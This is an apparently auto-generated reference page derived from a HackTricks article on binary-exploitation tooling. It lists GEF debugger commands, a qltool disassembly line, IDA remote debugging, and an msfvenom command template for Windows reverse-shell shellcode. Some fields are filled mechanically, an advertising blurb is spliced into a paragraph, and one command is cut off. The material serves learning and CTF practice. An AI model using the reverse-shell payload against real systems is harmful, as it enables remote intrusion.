# Exploiting Tools

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F9819B89577DC8CB`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/basic-stack-binary-exploitation-methodology/tools/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/basic-stack-binary-exploitation-methodology/tools/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

You could optionally use this fork of GEF which contains more interesting instructions.

## Concept

You could optionally use this fork of GEF which contains more interesting instructions.

## Objective

Reproduce the documented solution for Exploiting Tools and recover the flag.

## Prerequisites

- Install: apt-get install gdb

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Shellcodes
- [GEF](https://github.com/hugsy/gef)
- Backtrace to find functions called
- qtool

## Tools

gdb, checksec, objdump, strings, file, ghidra, strace

## Phases

### exploitation: Shellcodes

{% code overflow="wrap" %}

```bash
msfvenom /p windows/shell_reverse_tcp LHOST= LPORT= [EXITFUNC=thread] [-e x86/shikata_ga_nai] -b "\x00\x0a\x0d" -f c
```

### analysis: [GEF](https://github.com/hugsy/gef)

You could optionally use this fork of GEF which contains more interesting instructions.

**Expected:** help memory # Get help on memory command
canary # Search for canary value in memory
checksec #Check protections
p system #Find system function address
search-pattern "/bin/sh" #Search in the process memory
vmmap #Get memory mappings
xinfo  # Shows page, size, perms, memory area and offset of the addr in the page
memory watch 0x784000 0x1000 byte #Add a view always showinf this memory
got #Check got table
memory watch $_got()+0x18 5 #Watch a part of the got table

# Vulns detection
format-string-helper #Detect insecure format strings
heap-analysis-helper #Checks allocation and deallocations of memory chunks:NULL free, UAF,double free, heap overlap

#Patterns
pattern create 200 #Generate length 200 pattern
pattern search "avaaawaa" #Search for the offset of that substring
pattern search $rsp #Search the offset given the content of $rsp

#Shellcode
shellcode search x86 #Search shellcodes
shellcode get 61 #Download shellcode number 61

#Dump memory to file
dump binary memory /tmp/dum

### analysis: Backtrace to find functions called

When you have a statically linked binary all the functions will belong to the binary (and no to external libraries). In this case it will be difficult to identify the flow that the binary follows to for example ask for user input.\ You can easily identify this flow by running the binary with gdb until you are asked for input. Then, stop it with CTRL+C and use the bt (backtrace) command to see the functions called:

Documented artifact:
gef➤  bt
#0  0x00000000004498ae in ?? ()
#1  0x0000000000400b90 in ?? ()
#2  0x0000000000400c1d in ?? ()
#3  0x00000000004011a9 in ?? ()
#4  0x0000000000400a5a in ?? ()

### analysis: qtool

Get every opcode executed in the program.

```bash
qltool run -v disasm --no-console --log-file disasm.txt --rootfs ./ ./prog
```

### analysis: Debugging in remote linux

Inside the IDA folder you can find binaries that can be used to debug a binary inside a linux. To do so move the binary linux_server or linux_server64 inside the linux server and run it nside the folder that contains the binary: Then, configure the debugger: Debugger (linux remote) --> Proccess options...: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTri

```bash
./linux_server64 -Ppass
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/basic-stack-binary-exploitation-methodology/tools/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/basic-stack-binary-exploitation-methodology/tools/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
